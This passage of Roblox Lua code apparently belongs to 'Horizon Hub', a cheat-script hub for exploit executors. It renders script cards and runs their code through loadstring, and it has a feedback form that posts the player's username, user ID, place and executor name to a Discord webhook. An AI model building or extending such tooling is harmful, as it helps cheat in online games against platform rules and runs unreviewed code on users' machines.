							icon_url = avatarUrl,
							url = "https://www.roblox.com/users/" .. tostring(LocalPlayer.UserId) .. "/profile"
						},
						thumbnail = {
							url = avatarUrl
						},
						fields = {
							{name = "👤 Username", value = "`" .. LocalPlayer.Name .. "`", inline = true},
							{name = "📛 Display Name", value = "`" .. LocalPlayer.DisplayName .. "`", inline = true},
							{name = "🆔 User ID", value = "`" .. tostring(LocalPlayer.UserId) .. "`", inline = true},
							{name = "🎮 Place", value = "`" .. placeName .. "`", inline = true},
							{name = "📌 Place ID", value = "`" .. tostring(game.PlaceId) .. "`", inline = true},
							{name = "🔑 Job ID", value = "`" .. tostring(game.JobId):sub(1, 18) .. "...`", inline = true},
							{name = "💻 Executor", value = "`" .. tostring((identifyexecutor and identifyexecutor()) or (getexecutorname and getexecutorname()) or "Unknown") .. "`", inline = true},
							{name = "📱 Device", value = "`" .. (IsMobileDevice and "Mobile" or "PC") .. "`", inline = true},
							{name = "🎨 Theme", value = "`" .. tostring(CurrentTheme) .. "`", inline = true},
						},
						footer = {
							text = "Horizon Hub • Feedback System",
							icon_url = avatarUrl
						},
						timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ")
					}}
				}

				local ok = SendDiscordWebhook(payload)
				task.defer(function()
					if ok then
						SaveFeedbackCooldown(os.time())
						MsgBox.Text = ""
						CharCount.Text = "0 / 1000"
						SubmitBtn.Text = "SENT ✓"
						SendNotificationToast("Your " .. SelectedFeedbackType:lower() .. " was sent!", "success")
						task.wait(1.5)
					else
						SubmitBtn.Text = "FAILED"
						SendNotificationToast("Failed to send. Check your executor HTTP support.", "error")
						task.wait(1.8)
					end
					if SubmitBtn and SubmitBtn.Parent then
						SubmitBtn:SetAttribute("Busy", false)
						local rem = getFeedbackRemaining()
						if rem > 0 then
							SubmitBtn.Text = "WAIT " .. tostring(rem) .. "s"
						else
							SubmitBtn.Text = "SEND TO DISCORD"
						end
					end
				end)
			end)
		end)

		ContentContainer.CanvasSize = UDim2.new(0, 0, 0, 450)
		return
	end

	if CurrentCategory ~= "Home" and CurrentCategory ~= "Settings" and CurrentCategory ~= "Updates" and CurrentCategory ~= "Feedback" and CurrentCategory ~= "Executor" and CurrentCategory ~= "Servers" then
		SearchBox.Visible = true
		FilterSelector.Visible = true
		if not GridLayout.Parent then GridLayout.Parent = ContentContainer end

		local itemsRendered = 0
		
		local scriptsToRender = {}
		for _, scriptData in ipairs(MyCustomScripts) do
			local matchesCategory = false
			if CurrentCategory == "Favorites" then
				matchesCategory = ClientConfig.Favorites[scriptData.Name] == true
			else
				matchesCategory = (scriptData.Tag == CurrentCategory)
			end
			if matchesCategory then
				local include = true
				if CurrentFilterType == "Free" and not scriptData.IsFree then
					include = false
				elseif CurrentFilterType == "Paid" and scriptData.IsFree then
					include = false
				elseif CurrentFilterType == "Key System" and not scriptData.HasKey then
					include = false
				elseif CurrentFilterType == "No Key" and scriptData.HasKey then
					include = false
				end
				if include then
					table.insert(scriptsToRender, scriptData)
				end
			end
		end

		if searchFilter and searchFilter ~= "" then
			local filtered = {}
			local searchLower = searchFilter:lower()
			for _, scriptData in ipairs(scriptsToRender) do
				if scriptData.Name:lower():find(searchLower, 1, true) or (scriptData.Desc and scriptData.Desc:lower():find(searchLower, 1, true)) then
					table.insert(filtered, scriptData)
				end
			end
			scriptsToRender = filtered
		end

		if CurrentFilterType == "A-Z" then
			table.sort(scriptsToRender, function(a, b) return a.Name:lower() < b.Name:lower() end)
		elseif CurrentFilterType == "Z-A" then
			table.sort(scriptsToRender, function(a, b) return a.Name:lower() > b.Name:lower() end)
		end

		for _, scriptData in ipairs(scriptsToRender) do
			itemsRendered = itemsRendered + 1
			local cardFrame = Instance.new("Frame")
			cardFrame.Name = "ScriptCard_" .. itemsRendered
			cardFrame.Size = IsMobileDevice and UDim2.new(0, 240, 0, 200) or UDim2.new(0, 275, 0, 210)
			cardFrame.BackgroundColor3 = activeTheme.Card
			cardFrame.BorderSizePixel = 0
			cardFrame.Parent = ContentContainer
			Instance.new("UICorner", cardFrame).CornerRadius = UDim.new(0, 12)

			local cardStroke = Instance.new("UIStroke")
			cardStroke.Color = activeTheme.IsRainbow and RainbowColor or activeTheme.Stroke
			cardStroke.Thickness = 1
			cardStroke.Transparency = 0.65
			cardStroke.Parent = cardFrame

			AnimateCardEntrance(cardFrame)
			if itemsRendered % 5 == 0 then task.wait() end

			local favoriteBtn = Instance.new("TextButton")
			favoriteBtn.Name = "FavoriteBtn"
			favoriteBtn.Text = ClientConfig.Favorites[scriptData.Name] and "★" or "☆"
			favoriteBtn.Size = UDim2.new(0, 32, 0, 32)
			favoriteBtn.Position = UDim2.new(1, -42, 0, 10)
			favoriteBtn.Font = Enum.Font.GothamBold
			favoriteBtn.TextSize = 16
			favoriteBtn.TextColor3 = ClientConfig.Favorites[scriptData.Name] and Color3.fromRGB(255, 215, 0) or activeTheme.MutedText
			favoriteBtn.BackgroundColor3 = activeTheme.Background
			favoriteBtn.Parent = cardFrame
			Instance.new("UICorner", favoriteBtn).CornerRadius = UDim.new(0, 8)
			ApplyHoverAnimation(favoriteBtn, {BackgroundColor3 = Color3.fromRGB(40, 42, 40)}, {BackgroundColor3 = activeTheme.Background})

			local cardTitle = Instance.new("TextLabel")
			cardTitle.Name = "CardTitle"
			cardTitle.Text = scriptData.Name
			cardTitle.Size = UDim2.new(1, -55, 0, 36)
			cardTitle.Position = UDim2.new(0, 14, 0, 12)
			cardTitle.Font = Enum.Font.GothamBold
			cardTitle.TextSize = 14
			cardTitle.TextColor3 = activeTheme.Text
			cardTitle.TextXAlignment = Enum.TextXAlignment.Left
			cardTitle.TextYAlignment = Enum.TextYAlignment.Top
			cardTitle.TextWrapped = true
			cardTitle.TextTruncate = Enum.TextTruncate.AtEnd
			cardTitle.BackgroundTransparency = 1
			cardTitle.Parent = cardFrame

			local tagsFrame = Instance.new("Frame")
			tagsFrame.Size = UDim2.new(1, -28, 0, 22)
			tagsFrame.Position = UDim2.new(0, 14, 0, 52)
			tagsFrame.BackgroundTransparency = 1
			tagsFrame.Parent = cardFrame

			local tagsLayout = Instance.new("UIListLayout")
			tagsLayout.FillDirection = Enum.FillDirection.Horizontal
			tagsLayout.Padding = UDim.new(0, 6)
			tagsLayout.Parent = tagsFrame

			local freeTag = Instance.new("TextLabel")
			freeTag.Size = UDim2.new(0, 48, 0, 20)
			freeTag.Font = Enum.Font.GothamBold
			freeTag.TextSize = 10
			freeTag.Text = scriptData.IsFree and "FREE" or "PAID"
			freeTag.TextColor3 = scriptData.IsFree and Color3.fromRGB(46, 204, 113) or Color3.fromRGB(241, 196, 15)
			freeTag.BackgroundColor3 = scriptData.IsFree and Color3.fromRGB(20, 50, 30) or Color3.fromRGB(50, 40, 15)
			freeTag.Parent = tagsFrame
			Instance.new("UICorner", freeTag).CornerRadius = UDim.new(0, 5)

			if scriptData.HasKey then
				local keyTag = Instance.new("TextLabel")
				keyTag.Size = UDim2.new(0, 80, 0, 20)
				keyTag.Font = Enum.Font.GothamBold
				keyTag.TextSize = 10
				keyTag.Text = "KEY SYSTEM"
				keyTag.TextColor3 = Color3.fromRGB(231, 76, 60)
				keyTag.BackgroundColor3 = Color3.fromRGB(50, 20, 20)
				keyTag.Parent = tagsFrame
				Instance.new("UICorner", keyTag).CornerRadius = UDim.new(0, 5)
			else
				local noKeyTag = Instance.new("TextLabel")
				noKeyTag.Size = UDim2.new(0, 60, 0, 20)
				noKeyTag.Font = Enum.Font.GothamBold
				noKeyTag.TextSize = 10
				noKeyTag.Text = "NO KEY"
				noKeyTag.TextColor3 = Color3.fromRGB(52, 152, 219)
				noKeyTag.BackgroundColor3 = Color3.fromRGB(15, 30, 50)
				noKeyTag.Parent = tagsFrame
				Instance.new("UICorner", noKeyTag).CornerRadius = UDim.new(0, 5)
			end

			local catTag = Instance.new("TextLabel")
			catTag.Size = UDim2.new(0, 70, 0, 20)
			catTag.Font = Enum.Font.GothamBold
			catTag.TextSize = 10
			catTag.Text = scriptData.Tag or "Script"
			catTag.TextColor3 = activeTheme.MutedText
			catTag.BackgroundColor3 = activeTheme.Background
			catTag.Parent = tagsFrame
			Instance.new("UICorner", catTag).CornerRadius = UDim.new(0, 5)

			local cardDesc = Instance.new("TextLabel")
			cardDesc.Name = "CardDesc"
			cardDesc.Text = scriptData.Desc or ""
			cardDesc.Size = UDim2.new(1, -28, 0, 50)
			cardDesc.Position = UDim2.new(0, 14, 0, 82)
			cardDesc.Font = Enum.Font.GothamMedium
			cardDesc.TextSize = 12
			cardDesc.TextColor3 = activeTheme.MutedText
			cardDesc.TextWrapped = true
			cardDesc.TextXAlignment = Enum.TextXAlignment.Left
			cardDesc.TextYAlignment = Enum.TextYAlignment.Top
			cardDesc.BackgroundTransparency = 1
			cardDesc.Parent = cardFrame

			local executeBtn = Instance.new("TextButton")
			executeBtn.Name = "ExecuteBtn"
			executeBtn.Text = "EXECUTE"
			executeBtn.Size = UDim2.new(1, -100, 0, 38)
			executeBtn.Position = UDim2.new(0, 14, 1, -52)
			executeBtn.Font = Enum.Font.GothamBold
			executeBtn.TextSize = 13
			executeBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
			executeBtn.BackgroundColor3 = activeTheme.IsRainbow and RainbowColor or activeTheme.Accent
			executeBtn.Parent = cardFrame
			Instance.new("UICorner", executeBtn).CornerRadius = UDim.new(0, 8)
			ApplyHoverAnimation(executeBtn, {
				BackgroundColor3 = Color3.fromRGB(255, 255, 255),
				TextColor3 = Color3.fromRGB(20, 20, 20)
			}, {
				BackgroundColor3 = activeTheme.IsRainbow and RainbowColor or activeTheme.Accent,
				TextColor3 = Color3.fromRGB(255, 255, 255)
			})

			local reportBtn = Instance.new("TextButton")
			reportBtn.Name = "ReportBtn"
			reportBtn.Text = "⚠"
			reportBtn.Size = UDim2.new(0, 38, 0, 38)
			reportBtn.Position = UDim2.new(1, -52, 1, -52)
			reportBtn.Font = Enum.Font.GothamBold
			reportBtn.TextSize = 16
			reportBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
			reportBtn.BackgroundColor3 = Color3.fromRGB(180, 60, 60)
			reportBtn.Parent = cardFrame
			Instance.new("UICorner", reportBtn).CornerRadius = UDim.new(0, 8)
			reportBtn.MouseButton1Click:Connect(function()
				PlaySoundEffect(AUDIO_CLICK, 0.4)
				PendingFeedbackType = "Bug"
				PendingFeedbackPrefill = "Script report: " .. tostring(scriptData.Name) .. "\nCategory: " .. tostring(scriptData.Tag or "?") .. "\n\nDescribe the issue:\n"
				CurrentCategory = "Feedback"
				RenderScriptsViewEngine("")
				SendNotificationToast("Feedback opened for: " .. scriptData.Name, "info")
			end)

			executeBtn.MouseButton1Click:Connect(function()
				if executeBtn:GetAttribute("Busy") then return end
				executeBtn:SetAttribute("Busy", true)
				PlaySoundEffect(AUDIO_CLICK, 0.4)

				local originalText = executeBtn.Text
				executeBtn.Text = "LOADING..."
				executeBtn.AutoButtonColor = false

				SendNotificationToast("Loading: " .. scriptData.Name .. " (may take time on slow wifi)", "info")

				task.spawn(function()
					local ok, err = pcall(function()
						local fn, loadErr = loadstring(scriptData.Code)
						if not fn then
							error(loadErr or "Failed to compile script")
						end
						fn()
					end)

					task.defer(function()
						if ok then
							ClientConfig.ScriptsExecutedCount = (ClientConfig.ScriptsExecutedCount or 0) + 1
							pcall(SaveCurrentSettings)
							executeBtn.Text = "DONE"
							SendNotificationToast("Executed: " .. scriptData.Name, "success")
							task.wait(1.2)
						else
							executeBtn.Text = "FAILED"
							SendNotificationToast("Failed: " .. scriptData.Name .. " — check console / wifi", "error")
							warn("[Horizon] Script error:", err)
							task.wait(1.8)
						end
						if executeBtn and executeBtn.Parent then
							executeBtn.Text = originalText
							executeBtn:SetAttribute("Busy", false)
						end
					end)
				end)
			end)

			favoriteBtn.MouseButton1Click:Connect(function()
				PlaySoundEffect(AUDIO_CLICK, 0.4)
				if ClientConfig.Favorites[scriptData.Name] then
					ClientConfig.Favorites[scriptData.Name] = nil
					favoriteBtn.Text = "☆"
					favoriteBtn.TextColor3 = activeTheme.MutedText
				else
					ClientConfig.Favorites[scriptData.Name] = true
					favoriteBtn.Text = "★"
					favoriteBtn.TextColor3 = Color3.fromRGB(255, 215, 0)
				end
				SaveCurrentSettings()
			end)
		end

		if itemsRendered == 0 then
			EmptyNoticeLabel.Visible = false
			local emptyCard = Instance.new("Frame")
			emptyCard.Size = UDim2.new(1, -20, 0, 160)
			emptyCard.Position = UDim2.new(0, 10, 0, 20)
			emptyCard.BackgroundColor3 = activeTheme.Card
			emptyCard.BorderSizePixel = 0
			emptyCard.Parent = ContentContainer
			Instance.new("UICorner", emptyCard).CornerRadius = UDim.new(0, 12)

			local emptyTitle = Instance.new("TextLabel")
			emptyTitle.Size = UDim2.new(1, -24, 0, 28)
			emptyTitle.Position = UDim2.new(0, 12, 0, 24)
			emptyTitle.BackgroundTransparency = 1
			emptyTitle.Font = Enum.Font.GothamBold
			emptyTitle.TextSize = 16
			emptyTitle.TextColor3 = activeTheme.Text
			emptyTitle.Text = (CurrentCategory == "Favorites") and "No favorites yet" or "No scripts found"
			emptyTitle.Parent = emptyCard

			local emptyDesc = Instance.new("TextLabel")
			emptyDesc.Size = UDim2.new(1, -24, 0, 40)
			emptyDesc.Position = UDim2.new(0, 12, 0, 56)
			emptyDesc.BackgroundTransparency = 1
			emptyDesc.Font = Enum.Font.GothamSemibold
			emptyDesc.TextSize = 12
			emptyDesc.TextColor3 = activeTheme.MutedText
			emptyDesc.TextWrapped = true
			emptyDesc.TextXAlignment = Enum.TextXAlignment.Left
			emptyDesc.Text = (CurrentCategory == "Favorites")
				and "Star scripts you like — they'll show up here for quick access."
				or "Try another category or clear your search/filter."
			emptyDesc.Parent = emptyCard

			if CurrentCategory == "Favorites" then
				local goUni = Instance.new("TextButton")
				goUni.Size = UDim2.new(0, 160, 0, 34)
				goUni.Position = UDim2.new(0, 12, 0, 110)
				goUni.Text = "GO TO UNIVERSAL"
				goUni.Font = Enum.Font.GothamBold
				goUni.TextSize = 12
				goUni.TextColor3 = Color3.fromRGB(255, 255, 255)
				goUni.BackgroundColor3 = activeTheme.IsRainbow and RainbowColor or activeTheme.Accent
				goUni.Parent = emptyCard
				Instance.new("UICorner", goUni).CornerRadius = UDim.new(0, 8)
				goUni.MouseButton1Click:Connect(function()
					PlaySoundEffect(AUDIO_CLICK, 0.4)
					CurrentCategory = "Universal"
					RenderScriptsViewEngine("")
				end)
			end
		else
			EmptyNoticeLabel.Visible = false
		end

		ContentContainer.CanvasSize = UDim2.new(0, 0, 0, GridLayout.AbsoluteContentSize.Y + 20)
	end
end

SearchBox:GetPropertyChangedSignal("Text"):Connect(function()
	if CurrentCategory ~= "Home" and CurrentCategory ~= "Settings" and CurrentCategory ~= "Updates" and CurrentCategory ~= "Feedback" and CurrentCategory ~= "Executor" and CurrentCategory ~= "Servers" then
		RenderScriptsViewEngine(SearchBox.Text)
	end
end)

UserInputService.InputBegan:Connect(function(input, gameProcessed)
	if gameProcessed then return end
	if input.UserInputType ~= Enum.UserInputType.Keyboard then return end

	if ListeningForBind then
		ClientConfig.ToggleKey = input.KeyCode.Name
		ListeningForBind = false
		SaveCurrentSettings()
		SendNotificationToast("Toggle key set to " .. input.KeyCode.Name, "success")
		if CurrentCategory == "Settings" then
			RenderScriptsViewEngine("")
		end
		return
	end

	if ListeningForMouseBind then
		ClientConfig.UnlockMouseKey = input.KeyCode.Name
		ListeningForMouseBind = false
		SaveCurrentSettings()
		SendNotificationToast("Mouse unlock key set to " .. input.KeyCode.Name, "success")
		if CurrentCategory == "Settings" then
			RenderScriptsViewEngine("")
		end
		return
	end

	if input.KeyCode.Name == ClientConfig.ToggleKey then
		UI_Visible = not UI_Visible
		if UI_Visible then
			FrameContainer.Visible = true
			FrameContainer.Size = GetDeviceTargetBounds(true)
			TweenService:Create(FrameContainer, TweenInfo.new(0.4, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {
				Size = GetDeviceTargetBounds(false)
			}):Play()
		else
			TweenService:Create(FrameContainer, TweenInfo.new(0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.In), {
				Size = GetDeviceTargetBounds(true)
			}):Play()
			task.delay(0.25, function()
				if not UI_Visible then FrameContainer.Visible = false end
			end)
		end
	end

	if input.KeyCode.Name == ClientConfig.UnlockMouseKey then
		MouseUnlocked = not MouseUnlocked
		SendNotificationToast(MouseUnlocked and "Mouse unlocked" or "Mouse locked", "info")
	end
end)

CloseButton.MouseButton1Click:Connect(function()
	PlaySoundEffect(AUDIO_CLICK, 0.4)
	UI_Visible = false
	TweenService:Create(FrameContainer, TweenInfo.new(0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.In), {
		Size = GetDeviceTargetBounds(true)
	}):Play()
	task.delay(0.25, function()
		FrameContainer.Visible = false
	end)
end)

MinimizeButton.MouseButton1Click:Connect(function()
	PlaySoundEffect(AUDIO_CLICK, 0.4)
	UI_Visible = false
	TweenService:Create(FrameContainer, TweenInfo.new(0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.In), {
		Size = GetDeviceTargetBounds(true)
	}):Play()
	task.delay(0.25, function()
		FrameContainer.Visible = false
	end)
end)

local dragging = false
local dragStart = nil
local startPos = nil

FrameContainer.InputBegan:Connect(function(input)
	if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
		dragging = true
		dragStart = input.Position
		startPos = FrameContainer.Position
		input.Changed:Connect(function()
			if input.UserInputState == Enum.UserInputState.End then
				dragging = false
			end
		end)
	end
end)

UserInputService.InputChanged:Connect(function(input)
	if dragging and (input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch) then
		local delta = input.Position - dragStart
		FrameContainer.Position = UDim2.new(
			startPos.X.Scale, startPos.X.Offset + delta.X,
			startPos.Y.Scale, startPos.Y.Offset + delta.Y
		)
	end
end)

task.spawn(function()
	pcall(ApplyColorThemeScheme)
	FrameContainer.Visible = true
	FrameContainer.Size = GetDeviceTargetBounds(true)
	TweenService:Create(FrameContainer, TweenInfo.new(0.35, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
		Size = GetDeviceTargetBounds(false)
	}):Play()

	task.wait(0.15)
	pcall(function() RenderScriptsViewEngine("") end)

	task.spawn(function()
		if ClientConfig.FpsBoostEnabled then
			pcall(ApplyFpsBoost, ClientConfig.FpsBoostLevel or 1)
		end
	end)

	PlaySoundEffect(AUDIO_INTRO, 0.7)
	SendNotificationToast("Horizon Hub loaded successfully!", "success")

	-- Changelog popup once per version
	task.delay(0.9, function()
		if ClientConfig.LastSeenVersion == HUB_VERSION then return end
		ClientConfig.LastSeenVersion = HUB_VERSION
		pcall(SaveCurrentSettings)

		local modal = Instance.new("Frame")
		modal.Size = UDim2.new(0, 360, 0, 280)
		modal.Position = UDim2.new(0.5, 0, 0.5, 0)
		modal.AnchorPoint = Vector2.new(0.5, 0.5)
		modal.BackgroundColor3 = Themes[CurrentTheme] and Themes[CurrentTheme].Card or Color3.fromRGB(30, 30, 35)
		modal.BorderSizePixel = 0
		modal.ZIndex = 50
		modal.Parent = ScreenGui
		Instance.new("UICorner", modal).CornerRadius = UDim.new(0, 14)
		local st = Instance.new("UIStroke")
		st.Color = Themes[CurrentTheme] and Themes[CurrentTheme].Accent or Color3.fromRGB(46, 204, 113)
		st.Thickness = 1.5
		st.Parent = modal

		local title = Instance.new("TextLabel")
		title.Size = UDim2.new(1, -24, 0, 28)
		title.Position = UDim2.new(0, 12, 0, 12)
		title.BackgroundTransparency = 1
		title.Font = Enum.Font.GothamBold
		title.TextSize = 16
		title.TextColor3 = Color3.fromRGB(255, 255, 255)
		title.TextXAlignment = Enum.TextXAlignment.Left
		title.Text = "What's new — " .. HUB_VERSION
		title.ZIndex = 51
		title.Parent = modal

		local body = Instance.new("TextLabel")
		body.Size = UDim2.new(1, -24, 0, 180)
		body.Position = UDim2.new(0, 12, 0, 48)
		body.BackgroundTransparency = 1
		body.Font = Enum.Font.GothamSemibold
		body.TextSize = 13
		body.TextColor3 = Color3.fromRGB(200, 200, 205)
		body.TextXAlignment = Enum.TextXAlignment.Left
		body.TextYAlignment = Enum.TextYAlignment.Top
		body.TextWrapped = true
		body.ZIndex = 51
		body.Text = "• Executor page with multi-tabs\n• Server browser with player counts\n• Console dedupe for spam errors\n• Separate sound toggles\n• Mobile UI autoscale\n• Cross-server auto-exec improvements"
		body.Parent = modal

		local okbtn = Instance.new("TextButton")
		okbtn.Size = UDim2.new(1, -24, 0, 36)
		okbtn.Position = UDim2.new(0, 12, 1, -48)
		okbtn.Text = "GOT IT"
		okbtn.Font = Enum.Font.GothamBold
		okbtn.TextSize = 13
		okbtn.TextColor3 = Color3.fromRGB(255, 255, 255)
		okbtn.BackgroundColor3 = Themes[CurrentTheme] and Themes[CurrentTheme].Accent or Color3.fromRGB(46, 204, 113)
		okbtn.ZIndex = 51
		okbtn.Parent = modal
		Instance.new("UICorner", okbtn).CornerRadius = UDim.new(0, 8)
		okbtn.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			modal:Destroy()
		end)
	end)
end)

print("[Horizon Hub] Nexus Engine fully initialized.")
]=]
